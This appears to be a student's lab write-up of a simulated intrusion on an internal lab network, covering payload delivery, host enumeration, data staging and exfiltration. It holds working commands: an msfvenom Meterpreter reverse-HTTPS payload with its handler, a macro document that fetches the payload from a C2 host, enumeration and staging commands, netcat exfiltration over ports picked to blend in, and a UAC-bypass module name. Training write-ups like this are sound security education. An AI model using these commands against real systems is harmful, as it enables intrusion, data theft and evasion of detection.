# Phase 0/1: Initial Access & Payload Deployment / RAT development
For this phase, I chose to use the Malicious Document Deployment. First I created a rat using the meterpreter reverse_https module, using port 25565 as it is a high port, and is used somewhat commonly (minecraft servers) using the following command `msfvenom -p windows/x86/meterpreter/reverse_https LHOST=10.0.17.29 LPORT=25565 -f exe > rat_25565.exe﻿﻿`. Following, I setup msfconsole with the following
```
msfconsole -q
use windows/x86/meterpreter/reverse_https
set LPORT 25565
set LHOST 10.0.17.29
execute -j
```
After which i setup the malicious payload, which in this case was the malicious document. For this document, I largely used the same format as the one studied in Initial Access and Execution, in which using the defined AutoRun macro I was able to fetch the executable from the c2 server and start the rat by opening the document normally. In a real situation this could be a malicious actor adding this payload to an email with an important document to be opened.  Below is proof of execution, namely by the document requesting the payload (top section), meterpreter noticing the new session, and information about the session id.
<img width="1167" height="700" alt="image" src="https://github.com/user-attachments/assets/e61b6755-971e-47b8-8403-128c2e8663f3" />
From the provided captured output of `sessions`, the following information is given about each session
| Session ID | Name | Type | Information | Connection |
| --- | --- | --- | --- | --- |
| 4 | |         meterpreter x64/windows | DESKTOP-64LA2VE\champuser @ DESKTOP-64LA2VE | 10.0.17.29:25565 -> 10.0.17.33:49904 (10.0.17.33)|
| unique session id | name of the session if given | what kind of session this is; so in this case, lists that it's a 64bit meterpreter binary runninhg on windows | Information about the user connected to this session & hostname | information regarding the network connection (source ip:port -> destination ip:port) |
# Phase 2: Host Enumeration & Data Staging 
| module used | command issued | information gathered | Screenshot |
| --- | --- | --- | --- |
| enum_logged_on_users | `run post/windows/gather/enum_logged_on_users` | gives me more information about any currently active users |<img width="1115" height="477" alt="image" src="https://github.com/user-attachments/assets/d4a7252e-935f-4fe4-b103-2746ff6dcac5" /> |
| enum_applications | `run post/windows/gather/enum_applications` | gives me a list of all installed applications, or possible attack surfaces. | <img width="1115" height="637" alt="image" src="https://github.com/user-attachments/assets/db31db79-2ba5-4a68-9c33-830eb74983c8" /> |
| enum_devices | `run post/windows/gather/enum_devices` | gives me information about the target device | <img width="1115" height="80" alt="image" src="https://github.com/user-attachments/assets/68df3370-446e-410c-9f9a-27a3b92f5980" /> |
| gather_env | `run post/multi/gather/env` | lists the current enviroment variables for current user |  <img width="1115" height="528" alt="image" src="https://github.com/user-attachments/assets/509219f0-d6cf-4df3-8fb7-1c007c7b5561" /> |
| enum_hostfile | ` run post/windows/gather/enum_hostfile` | get current contents of hostfile |  <img width="1115" height="63" alt="image" src="https://github.com/user-attachments/assets/ef728232-875d-4cdd-85bc-503710050f03" /> |

## Enumeration Script 
The enumeration script that I used gathers the following:
| Command | What it's gathering |
| --- | --- |
| `whoami /all > C:\temp\whoami.log 2>&1` | information about the user |
| `tasklist > C:\temp\processes.log 2>&1` | current processes |
| `netstat > C:\temp\conn.log 2>&1` | current connections |
| `net start > C:\temp\services.log 2>&1` | current running services | 
| `net user > C:\temp\users.log 2>&1` | all users | 
| `net localgroup > C:\temp\groups.log 2>&1` | all groups |
| `net localgroup "Administrators" > C:\temp\admin_members.log 2>&1` | all members of the Administrator Group |
| `ipconfig /all > C:\temp\net.log 2>&1` | current configuration of all network interfaces | 
| `netsh advfirewall firewall show rule name=all > C:\temp\firewall_rules.log 2>&1` | all current firewall rules |
| `arp -a > C:\temp\arptable.log 2>&1` | current arp table | 
| `net sessions > C:\temp\smb_sess.log 2>&1` | any active smb sessions | 
| `systeminfo > C:\temp\sysinfo.log 2>&1` | information about the host | 
| `quser > C:\temp\rdp_sess 2>&1` | any active rdp sessions | 
| `route.exe print > C:\temp\routes.log 2>&1` | list all current routes |
| `sc.exe queryex type=driver > C:\temp\drivers.log 2>&1` | status and information about all drivers |
| `sc.exe queryex type=service status=all > C:\temp\service_ex.log 2>&1` | get extended information about active services | 
| `wmic.exe product get name > C:\temp\products.log 2>&1` | all installed products | 

For compression, I used tar to compress to a tar.gz using `tar -caf enums.tar.gz "C:\temp\*.log`.


# Phase 3: Non-Standard Data Exfil
For exfiltration, I ended up resorting to using netcat  due to my initial use of ports 25565 and 19132, which are (somewhat) commonly used udp ports for minecraft servers (but also due to time constraints). The traffic therefore can blend in. Obviously, an organization can block any uneccessary port usage, and only allow those required for usage & preform DPI to verify the packets match typical usage. 
To decompress on the C2 after exfil, I first ensure the hashes match and then extract the archive using `tar xvpf exfil.tar.gz`. I use the x,v,p, and f flags to extract the files from the archive verbosely whilst preserving permissions (nothing special here, it's just my habit).

<img width="1115" height="1192" alt="image" src="https://github.com/user-attachments/assets/db49a9a0-39e0-4025-9b47-43c7959b3540" />


# Phase 4: Local Privilege Escalation
 exploit/windows/local/bypassuac_sluihijack

# Phase 5: Log Analysis & Detection Evasion Review 
